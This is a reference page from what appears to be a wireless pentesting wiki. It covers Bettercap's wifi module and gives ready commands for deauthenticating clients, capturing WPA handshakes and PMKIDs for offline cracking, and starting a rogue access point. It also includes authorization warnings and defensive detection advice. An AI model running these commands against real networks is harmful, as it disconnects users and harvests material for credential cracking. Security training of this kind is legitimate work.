# Bettercap

Bettercap is a modular network-attack and reconnaissance framework whose `wifi` module discovers access points and clients, deauthenticates stations, forces associations, and captures handshakes — all from an interactive session or scripted caplets.

## Overview

Bettercap wraps 802.11 reconnaissance and attacks into a single console. The `wifi` module puts an adapter into monitor mode, enumerates APs and clients into a live table, and can launch deauth or association attacks to capture WPA/WPA2 handshakes and PMKIDs. Sessions are driven interactively, through a web UI, or via **caplets** — scripts of Bettercap commands with a `.cap` extension. A configurable **ticker** repeatedly prints status so you can watch the RF environment update.

> Note: The `wifi` module needs a monitor-mode-capable adapter. Start Bettercap with `-iface wlan0` and the module handles monitor mode via `wifi.recon on`.

## Installation

```bash
sudo apt update && sudo apt install bettercap
```

Or run the maintained container:

```bash
sudo docker run -it --privileged --net=host bettercap/bettercap -iface wlan0
```

Verify:

```bash
bettercap -version
```

## Syntax

```bash
sudo bettercap -iface <interface> [-caplet <file.cap>] [-eval "<commands>"]
```

## Parameters

| Option / Command | Description |
|---|---|
| `-iface <iface>` | Interface Bettercap binds to at launch |
| `-caplet <file>` | Run a caplet script on start |
| `-eval "<cmds>"` | Run semicolon-separated commands then drop to the prompt |
| `wifi.recon on/off` | Start/stop 802.11 discovery (enables monitor mode) |
| `wifi.recon.channel <n>` | Lock recon to specific channel(s) |
| `wifi.show` | Print the discovered AP/client table |
| `wifi.deauth <BSSID>` | Deauthenticate clients of a target AP (`all` for every AP) |
| `wifi.assoc <BSSID>` | Send association frames to capture a PMKID (clientless) |
| `wifi.ap` | Spin up a rogue access point |
| `set wifi.handshakes.file <path>` | Where captured handshakes are written (pcap) |

## Examples

Launch against an adapter and start discovery:

```bash
sudo bettercap -iface wlan0
```

At the `wlan0 » ` prompt:

```text
wifi.recon on
wifi.show
```

Capture a handshake by deauthing a target and saving to pcap:

```text
set wifi.handshakes.file /root/handshakes.pcap
wifi.recon.channel 6
wifi.deauth AA:BB:CC:DD:EE:FF
```

Attempt a clientless PMKID capture via association:

```text
wifi.assoc AA:BB:CC:DD:EE:FF
```

Run everything non-interactively with `-eval`:

```bash
sudo bettercap -iface wlan0 -eval "wifi.recon on; wifi.recon.channel 6; wifi.deauth AA:BB:CC:DD:EE:FF"
```

## Practical Usage

### Caplets

A caplet automates a session. Save the following as `wifi-recon.cap` and run it with `-caplet wifi-recon.cap`:

```text
set wifi.handshakes.file /root/handshakes.pcap
wifi.recon on
set ticker.commands "clear; wifi.show"
ticker on
```

### The ticker

`ticker on` re-runs `ticker.commands` every second (configurable with `set ticker.period`), giving a refreshing dashboard of the current AP/client table — the Bettercap equivalent of watching an airodump screen.

### pcap output

Handshakes and PMKIDs land in the file set by `wifi.handshakes.file` as standard pcap, ready for [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) or hashcat. Bettercap also aggregates them so a single file can hold captures from many networks.

## Tips

> Tip: `set wifi.handshakes.aggregate false` writes one pcap per network instead of a combined file — cleaner when cracking targets separately.

> Tip: Use `wifi.assoc` before resorting to `wifi.deauth`; the association (PMKID) route is clientless and far less disruptive.

> Tip: The web UI (`ui.cap` caplet, `http-ui`) gives a point-and-click view of the same `wifi` module for demos.

## Security Considerations

- `wifi.deauth` transmits forged management frames and disconnects real users — it is an active, noisy attack that must be inside your authorized scope.
- Rogue-AP features (`wifi.ap`) can capture credentials; use them only in a controlled lab or sanctioned engagement.
- Bettercap runs as root and can pivot into MITM modules — isolate the testing host from production networks.

> **Warning:** Only run `wifi.deauth`, `wifi.assoc`, or `wifi.ap` against networks you are explicitly authorized to test. Handshake and PMKID capture collects material used to crack credentials.

**Blue-team detection & mitigation:** A [WIDS](../Enterprise-Wireless-Security-and-Reporting/Wireless-Intrusion-Detection-Systems.md) flags Bettercap's activity through the same signatures as native tools — bursts of deauthentication/disassociation frames, association requests with no data follow-through (PMKID harvesting), and unexpected beacons from `wifi.ap`. Mitigate by enabling 802.11w Protected Management Frames (PMF), which drops the forged deauth/disassoc frames `wifi.deauth` relies on, and by monitoring for rogue BSSIDs advertising trusted SSIDs.

## Troubleshooting

| Symptom | Cause / Fix |
|---|---|
| `wifi.recon` fails to start | Adapter can't do monitor mode, or NetworkManager holds it — run `airmon-ng check kill` |
| Empty `wifi.show` table | Still channel-hopping or wrong band — pin with `wifi.recon.channel` |
| Deauth has no effect | Target is 802.11w (PMF) protected — see [Deauthentication-Attacks-Not-Working-on-AX5400-Wi-Fi-6-Router](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks-Not-Working-on-AX5400-Wi-Fi-6-Router.md) |
| No handshake saved | `wifi.handshakes.file` not set, or no client reconnected after deauth |
| `permission denied` | Bettercap must run as root (`sudo`) |

## References

- Bettercap documentation: https://www.bettercap.org/
- WiFi module reference: https://www.bettercap.org/modules/wifi/
- Bettercap GitHub: https://github.com/bettercap/bettercap

## Related

- [Wireless Reconnaissance & Traffic Analysis](Readme.md) — module index for this topic
- [Wireless-Reconnaissance-Methodology](Wireless-Reconnaissance-Methodology.md) — Bettercap as an all-in-one recon/attack console
- [Airodump-ng](Airodump-ng.md) — Aircrack-ng equivalent for discovery and handshake capture
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — the mechanism behind `wifi.deauth`
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — cracks the handshake pcaps Bettercap writes
- [Wireshark-for-WiFi-Analysis](Wireshark-for-WiFi-Analysis.md) — inspect the captured pcap frames
